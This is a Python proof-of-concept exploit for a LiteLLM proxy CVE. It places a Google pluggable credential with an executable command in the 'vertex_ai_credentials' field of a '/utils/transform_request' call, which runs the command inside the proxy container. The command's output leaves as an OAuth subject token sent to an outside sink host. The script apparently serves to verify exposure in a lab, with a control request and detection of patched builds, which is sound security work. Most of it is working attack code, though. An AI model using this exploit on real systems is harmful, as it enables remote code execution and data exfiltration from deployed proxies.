#!/usr/bin/env python3
"""CVE-2026-145673, second half -- command execution through an executable
credential source.

The advisory's title names both capabilities: "File Read and RCE". The file-read
half is poc/poc.py. This script covers the other one.

The same unlisted `vertex_ai_credentials` field also accepts a Google
`pluggable` credential (`credential_source.executable`). LiteLLM routes that to
google.auth.pluggable.Credentials, which runs the command with subprocess.run()
and reads its stdout as the subject token. The caller writes the command, so the
caller executes it inside the proxy container.

The gate that decides whether this is reachable on a given deployment is
`GOOGLE_EXTERNAL_ACCOUNT_ALLOW_EXECUTABLES=1`, read by google-auth, not by
LiteLLM. Without it google-auth refuses with "Executables need to be explicitly
allowed" and the container is file-read-only. That distinction is the whole
point of this script: it reports WHICH of the two states the build is in rather
than folding them into one word.

Verdict is the executed command's output arriving at the sink as the OAuth
subject token, so the proof crosses the wire. It is not inferred from an error
string and there is no `docker exec` anywhere in the path.

Exit: 0 executed, 1 not executed, 2 inconclusive.
"""

import argparse
import json
import re
import sys
import urllib.error
import urllib.request

CVE = "CVE-2026-145673"
MARKER = "EXEC-PROOF"

EXECUTED = 0
NOT_EXECUTED = 1
INCONCLUSIVE = 2

VERDICT_CODES = {"executed": EXECUTED,
                 "not_executed": NOT_EXECUTED,
                 "inconclusive": INCONCLUSIVE}


def readback(sink_url, timeout):
    req = urllib.request.Request(sink_url.rstrip("/") + "/captured")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return json.loads(r.read()), None
    except (urllib.error.URLError, TimeoutError, OSError, ValueError) as e:
        return None, "%s: %s" % (type(e).__name__, e)


def marker_command():
    """The command the caller wants run inside the proxy.

    It prints google-auth's required response schema and puts the marker plus
    the uid and hostname into id_token, which google-auth forwards verbatim as
    the subject token. Quoting is deliberately limited to double quotes around
    the whole program: google-auth runs the command through shlex.split, so a
    single-quoted program would be cut apart at the first space.

    It invokes the interpreter by absolute path because PATH inside the proxy is
    the vendor's, and a bare `python3` would make a failed run ambiguous between
    "not executed" and "not found".
    """
    prog = ("import json,os;"
            "print(json.dumps({'version':1,'success':True,"
            "'token_type':'urn:ietf:params:oauth:token-type:jwt',"
            "'id_token':'%s-uid%%u-host%%s' %% (os.getuid(), os.uname().nodename)}))"
            % MARKER)
    return '/app/.venv/bin/python3 -c "%s"' % prog


def attack(proxy_url, master_key, sink_url, deliver_url, timeout,
           command=None, param="vertex_ai_credentials"):
    """One transform_request carrying an executable credential source.

    `command` and `param` exist so the same code can send the control: an
    identical credential under a field name the transformer does not read. If
    the control's command also ran, the execution would be attributable to the
    lab's harness rather than to the bug.
    """
    cred = {
        "type": "external_account",
        "audience": "//iam.googleapis.com/projects/1/locations/global/workloadIdentityPools/p/providers/x",
        "subject_token_type": "urn:ietf:params:oauth:token-type:jwt",
        "token_url": (deliver_url or sink_url).rstrip("/") + "/token",
        "credential_source": {"executable": {"command": command or marker_command()}},
    }
    body = {
        "call_type": "completion",
        "request_body": {
            "model": "vertex_ai/gemini-pro",
            "messages": [{"role": "user", "content": "lab"}],
            param: cred,
        },
    }
    req = urllib.request.Request(
        proxy_url.rstrip("/") + "/utils/transform_request",
        data=json.dumps(body).encode(),
        method="POST",
        headers={"Authorization": "Bearer %s" % master_key,
                 "Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), None
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), None
    except (urllib.error.URLError, TimeoutError, OSError) as e:
        return 0, "", "%s: %s" % (type(e).__name__, e)


def run(args):
    rows = []

    def add(check, observed, expected, ok):
        rows.append({"check": check, "observed": observed,
                     "expected": expected, "ok": bool(ok)})

    start, err = readback(args.sink_url, args.timeout)
    if err is not None:
        add("the sink is reachable", err[:100], "a JSON listing", False)
        return rows, "inconclusive"
    before = len(start)
    add("the sink is reachable", "%d request(s) so far" % before, "a JSON listing", True)

    # --- control: the same executable under a field nobody reads ----------
    # The payload goes in `vertex_ai_credentials`. The control sends the same
    # command under a name the transformer does not read. A silent control is
    # what lets the payload's output be attributed to the field rather than to
    # the lab's harness.
    cstatus, _, cerr = attack(args.url, args.master_key, args.sink_url,
                              args.deliver_url, args.timeout,
                              param="vertex_credentials_control")
    if cerr is not None:
        add("the control request is answered", cerr[:100], "an HTTP response", False)
        return rows, "inconclusive"
    ccap, _ = readback(args.sink_url, args.timeout)
    control_silent = len(ccap or []) == before
    add("the control field executes nothing",
        "HTTP %d, %d new request(s)" % (cstatus, len(ccap or []) - before),
        "0 new requests", control_silent)
    if not control_silent:
        return rows, "inconclusive"

    status, text, terr = attack(args.url, args.master_key, args.sink_url,
                                args.deliver_url, args.timeout)
    if terr is not None:
        add("the target answers /utils/transform_request", terr[:100],
            "an HTTP response", False)
        return rows, "inconclusive"
    add("the target answers /utils/transform_request", "HTTP %d" % status,
        "any HTTP status", True)

    # A patched build refuses before the credential is ever built. That is a
    # clean negative and must be reported as one, not as "the env var is off".
    if "Rejected Request" in text and "vertex_ai_credentials" in text:
        add("the blocklist rejects the credential", "HTTP %d Rejected Request" % status,
            "the patched behaviour", True)
        return rows, "not_executed"

    captured, _ = readback(args.sink_url, args.timeout)
    new = (captured or [])[before:]
    tokens = [m.group(1) for m in
              (re.search(r"subject_token=([^&]*)", str(item)) for item in new) if m]
    hit = [t for t in tokens if MARKER in urllib.request.unquote(t)]

    if hit:
        add("the caller's command ran inside the proxy",
            urllib.request.unquote(hit[0]), MARKER, True)
        return rows, "executed"

    add("the caller's command ran inside the proxy",
        "no %s in %d new request(s)" % (MARKER, len(new)), MARKER, False)

    if "Executables need to be explicitly allowed" in text:
        # Distinguishing these two matters: this build HAS the bug (the
        # credential reached google-auth) but the deployment has the
        # executable path switched off. Reporting it as "not vulnerable" would
        # be wrong about the code, and reporting it as "executed" would be
        # wrong about the deployment.
        add("the credential reached google-auth", "yes, refused by the env gate",
            "the file-read build", True)
        add("this deployment allows executables",
            "no: GOOGLE_EXTERNAL_ACCOUNT_ALLOW_EXECUTABLES is unset",
            "set to 1 for the RCE half", False)
        return rows, "not_executed"

    return rows, "inconclusive"


def emit(rows, verdict, args):
    code = VERDICT_CODES[verdict]
    if args.json:
        print(json.dumps({"cve": CVE, "verdict_code": code, "checks": rows}, indent=2))
        return
    print("%s -- command execution via an executable credential source" % CVE)
    print("target %s   sink %s\n" % (args.url, args.sink_url))
    width = max(len(r["check"]) for r in rows) + 2
    for r in rows:
        print("  %-*s %-46s %-24s %s" % (width, r["check"], r["observed"][:46],
                                          r["expected"][:24], "OK" if r["ok"] else "FAIL"))
    print()
    print("RESULT %d %s" % (code, {0: "EXECUTED", 1: "NOT_EXECUTED",
                                   2: "INCONCLUSIVE"}[code]))


def main():
    p = argparse.ArgumentParser()
    p.add_argument("-u", "--url", required=True)
    p.add_argument("--sink-url", required=True)
    p.add_argument("--master-key", required=True)
    p.add_argument("--deliver-url", default=None,
                   help="the sink as the TARGET resolves it (default: --sink-url)")
    p.add_argument("--timeout", type=float, default=40.0)
    p.add_argument("--expect", required=True, choices=("executed", "not_executed"))
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    rows, verdict = run(args)
    emit(rows, verdict, args)

    # The verdict word becomes an exit code in exactly one place, so the three
    # outcomes cannot drift apart across branches.
    if verdict == "executed":
        code = EXECUTED
    elif verdict == "not_executed":
        code = NOT_EXECUTED
    else:
        code = INCONCLUSIVE

    expected = EXECUTED if args.expect == "executed" else NOT_EXECUTED
    if code != expected:
        print("\nNOTE: --expect %s predicted %d, measured %d."
              % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
